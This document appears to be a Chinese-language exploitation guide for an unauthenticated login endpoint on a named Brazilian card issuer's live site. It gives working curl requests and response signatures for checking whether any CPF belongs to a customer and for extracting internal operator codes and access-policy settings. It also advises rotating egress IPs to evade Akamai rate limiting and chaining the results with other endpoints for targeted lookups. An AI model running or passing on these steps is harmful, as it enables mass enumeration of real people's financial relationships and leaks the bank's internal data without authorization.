# bcpamat /desmaterializacao/loginSsoDesmat/autenticar —— 匿名 CPF 存在性 oracle + 业务用户元数据泄露

## 0. 结论速览

- 端点：`POST https://bcpamat.bradescard.com.br/desmaterializacao/loginSsoDesmat/autenticar`
- 鉴权：**无**。零 Cookie、零 Authorization、零会话即可调用。
- 校验逻辑缺陷：请求体里的 `codAcesso`（访问码）**完全不参与校验**，服务端只按 `cpf` 去客户/提案库查记录。
- 效果：
  1. 可判定任意 CPF 是否存在于该发卡/提案客户库（存在性 oracle）；
  2. 命中时返回内部元数据：内部操作员账号编码（`cusuarIncl` / `cusuarManut`）、记录时间戳（`hmanutReg`）、访问控制策略参数（`qHoraLimResptSmsCatao`、`qTentvAcssoPagPpstaCatao`）、`codSituacaoAcesso`；
  3. 返回 `qtddTentativasAcesso`（服务端尝试计数，随请求递增）。
- 边界（务必写清楚，避免后续误判为会话接管）：`retornoAcesso=false`，`token.accessToken=""` —— **不签发任何 token**，不能直接拿去做一跳登录；且真实 CPF 有尝试计数（疑似上限 10），**不可用于访问码爆破**。

## 1. 前置条件

- 能访问 `bcpamat.bradescard.com.br:443`（Akamai 边缘即可；历史上源站 `200.155.84.122:443` 直连 TCP 超时，故不需要也不建议 `--resolve` 绕过边缘）。
- 本机挂系统代理 / 代理池 / fake-ip 时必须 `--noproxy '*'`（Python 端 `ProxyHandler({})` 或 `trust_env=False`），否则代理页会返回 200 HTML 造成假阳性。
- 至少准备 1 个真实存在（格式合法、校验位正确且确实在库）的 CPF 做阳性对照，1~2 个构造的同格式 CPF 做阴性对照。

## 2. 请求（三步对照）

### 步骤 A：匿名命中 —— 真实 CPF + 任意 codAcesso

```bash
curl -sk --noproxy '*' -w '\n%{http_code} %{size_download}\n' \
  -H 'Content-Type: application/json' \
  -X POST 'https://bcpamat.bradescard.com.br/desmaterializacao/loginSsoDesmat/autenticar' \
  --data '{"cpf":"<你手上的真实CPF，11位>","codAcesso":"12345678"}'
```

响应（200，约 361B，节选，字段名原样保留）：

```json
{"user":{"codAcesso":"12345678","codSituacaoAcesso":2,"cpf":"<CPF>",
 "listar":{"cusuarIncl":"<内部操作员编码，形如 A+6位>","cusuarManut":"<内部操作员编码，形如 I+6位>",
  "hinclReg":0,"hmanutReg":1691743172000,"nCtrlParmSistAcsso":1,
  "qHoraLimResptSmsCatao":48,"qTentvAcssoPagPpstaCatao":10},
 "qtdTentativasExcedida":false,"qtddTentativasAcesso":1,"retornoAcesso":false},
 "token":{"accessToken":""}}
```

判据：200 且 body 里出现 `"cpf"` / `"listar"` / `"qtddTentativasAcesso"`，字节数 ≈361。

### 步骤 B：证明 codAcesso 不参与校验

同一 CPF，把 `codAcesso` 换成 `00000000`（或其他任意 8 位）：

```bash
--data '{"cpf":"<同一个真实CPF>","codAcesso":"00000000"}'
```

仍返回 200 / 361B，结构完全一致，`codAcesso` 只是原样回显；唯一变化是 `qtddTentativasAcesso` 累加（1 → 3）。**说明登录凭据没有被校验**，命中与否只由 CPF 决定。

### 步骤 C：阴性对照 —— 不存在的同格式 CPF

```bash
--data '{"cpf":"12345678909","codAcesso":"12345678"}'
```

响应 200，约 75B：

```json
{"user":{"message":"Informações inválidas."},"token":{"accessToken":""}}
```

（`52998224725` 等构造 CPF 同样 75B，可作第二阴性对照。）

**判据总结**：`200 + ≈361B + 含 "listar"` = CPF 存在于客户库；`200 + ≈75B + message=Informações inválidas.` = 不存在。状态码恒为 200，**必须用字节数/JSON 键分叉**。

## 3. 可选：边界与阴性测试（做过的都记下来，省下次重复）

- body 里追加 `instance` / `url` / `host` / `service` / `downstream` 等键 → 仍 200/75B，**无内网 URL / 服务名回显**（试过，不通）。
- `cpf` 或 `codAcesso` 传数组 → `400 / 111B` 通用错误体：`{"status":400,"error":"Bad Request","path":"/loginSsoDesmat/autenticar"}`（Jackson 反序列化拒绝，不是 WAF）。

## 4. 常见失败原因

| 现象 | 原因 |
|---|---|
| 返回 200 HTML 而不是 JSON | 挂了系统代理/fake-ip，命中的是代理页；加 `--noproxy '*'` |
| 连接超时 / 重置 | 试图直连源站 `200.155.84.122`；应走公网边缘域名 |
| 所有 CPF 都返回 75B | 用的 CPF 不在该库，或校验位非法被上游当成无效输入；换真实在库 CPF |
| 返回 429 / 挑战页 | 请求过密或出口 IP 被 Akamai 风控；放慢到 ≥2s/请求并轮换出口 |

## 5. 影响与处置口径

- 单点影响：medium —— 客户存在性枚举（面向巴西 CPF 池可批量筛选发卡客户）+ 内部操作员编码/访问策略参数泄露。
- 叠加价值：与同类零鉴权端点组合时，可用它把 CPF 空间先收敛到"真实客户"，再对 `/vendas/*` 等端点做按 CPF 的定向查询。
- 限制：不签发 token，非登录绕过；有服务端尝试计数，禁止拿它跑访问码字典。